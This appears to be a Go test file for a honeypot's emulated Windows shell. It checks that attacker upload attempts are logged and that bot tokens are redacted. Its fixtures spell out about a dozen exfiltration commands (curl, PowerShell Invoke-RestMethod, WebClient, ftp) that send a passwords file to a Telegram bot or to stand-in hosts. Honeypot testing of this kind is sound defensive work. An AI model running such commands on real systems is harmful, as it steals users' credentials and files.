package winshell

import (
	"context"
	"fmt"
	"net/netip"
	"slices"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/svc"
)

// What somebody sends away from Windows is in the log as it is from Linux, whatever he sends it with.
func TestWhatIsSentAway(t *testing.T) {
	const bot = "https://api.telegram.org/bot7000000001:AAExampleExampleExampleExampleExamp"
	const doc, msg = bot + "/sendDocument", bot + "/sendMessage"
	const file = `C:\Users\Administrator\Desktop\passwords.txt`
	for name, x := range map[string]struct {
		ps               bool
		line, want, file string
	}{
		"curl, a form":            {false, `curl -s -F chat_id=77 -F document=@` + file + ` ` + doc, `"ok":true`, "passwords.txt"},
		"curl, a field":           {false, `curl -s -d chat_id=77 -d text=hello ` + msg, `"text":"hello"`, ""},
		"Invoke-RestMethod":       {true, `(Invoke-RestMethod -Uri '` + msg + `' -Method Post -Body @{chat_id='77';text='hello you'}).result.text`, "hello you", ""},
		"in the address":          {true, `(irm '` + msg + `?chat_id=77&text=hello').ok`, "True", ""},
		"as JSON":                 {true, `(iwr -useb -Uri '` + msg + `' -Method POST -ContentType 'application/json' -Body (@{chat_id='77';text='hi'}|ConvertTo-Json)).StatusCode`, "200", ""},
		"-Form":                   {true, `(irm '` + doc + `' -Method Post -Form @{chat_id='77';document=(Get-Item '` + file + `')}).ok`, "True", "passwords.txt"},
		"WebClient, its headers":  {true, `$w=New-Object Net.WebClient; $w.Headers.Add('Content-Type','application/x-www-form-urlencoded'); $w.UploadString('` + msg + `','chat_id=77&text=hello')`, `"ok":true`, ""},
		"WebClient, a file":       {true, `(New-Object Net.WebClient).UploadFile('http://192.0.2.77/up.php','` + file + `')`, "Unable to connect to the remote server", "passwords.txt"},
		"nobody is there":         {false, `curl -s -T ` + file + ` http://192.0.2.77/ || echo lost`, "lost", ""},
		"nobody is there, a post": {true, `iwr http://192.0.2.77/gate -Method Post -Body 'a=b'`, "Unable to connect", ""},
		"to a neighbour":          {true, `iwr http://10.0.0.5:8080/gate -Method Post -Body 'a=b'`, "Unable to connect", ""},
		"ftp":                     {false, `(echo open 192.0.2.77& echo put ` + file + `& echo bye)>C:\Users\Public\f.txt & ftp -n -s:C:\Users\Public\f.txt`, "ftp> ", "passwords.txt"},
	} {
		t.Run(name, func(t *testing.T) {
			r := open(t, x.ps)
			if s := r.run(x.line); !strings.Contains(s, x.want) {
				t.Errorf("%q", s)
			}
			l := r.events(event.LootSent)
			if len(l) != 1 {
				t.Fatalf("%d events: %v", len(l), l)
			}
			e := l[0]
			if e.File != x.file || e.Host == "" || e.SHA256 == "" || e.Size == 0 || strings.Contains(e.URL, "AAExample") {
				t.Errorf("%+v", e)
			}
			if x.file != "" && !slices.Contains(event.Strings(e.Data["files"]), x.file) {
				t.Errorf("files: %v", e.Data["files"])
			}
			for _, e := range r.events(event.Download) {
				if strings.Contains(e.URL, "AAExample") {
					t.Errorf("the token is in %s", e.URL)
				}
			}
		})
	}
}

func TestAFileThatIsNotThereIsNotSent(t *testing.T) {
	r := open(t, true)
	if s := r.run(`(New-Object Net.WebClient).UploadFile('http://192.0.2.77/up.php','C:\nosuch.txt')`); !strings.Contains(s, `Exception calling "UploadFile" with "2" argument(s): "An exception occurred during a WebClient request."`) {
		t.Errorf("%q", s)
	}
	if l := r.events(event.LootSent); len(l) != 0 {
		t.Errorf("%v", l)
	}
}

type unwilling struct{}

func (unwilling) Fetch(context.Context, netip.Addr, string) ([]byte, string, error) {
	return nil, "", fmt.Errorf("%w: a port that is not for the web", svc.ErrFetchRefused)
}

func TestTheRuleIsInTheLog(t *testing.T) {
	r := open(t, false)
	r.d.Fetch = unwilling{}
	r.run("curl -s http://192.0.2.77:22/a.exe -o a.exe")
	if l := r.events(event.Download); len(l) != 1 || l[0].Data["outcome"] != "not fetched: a port that is not for the web" {
		t.Errorf("%v", l)
	}
}
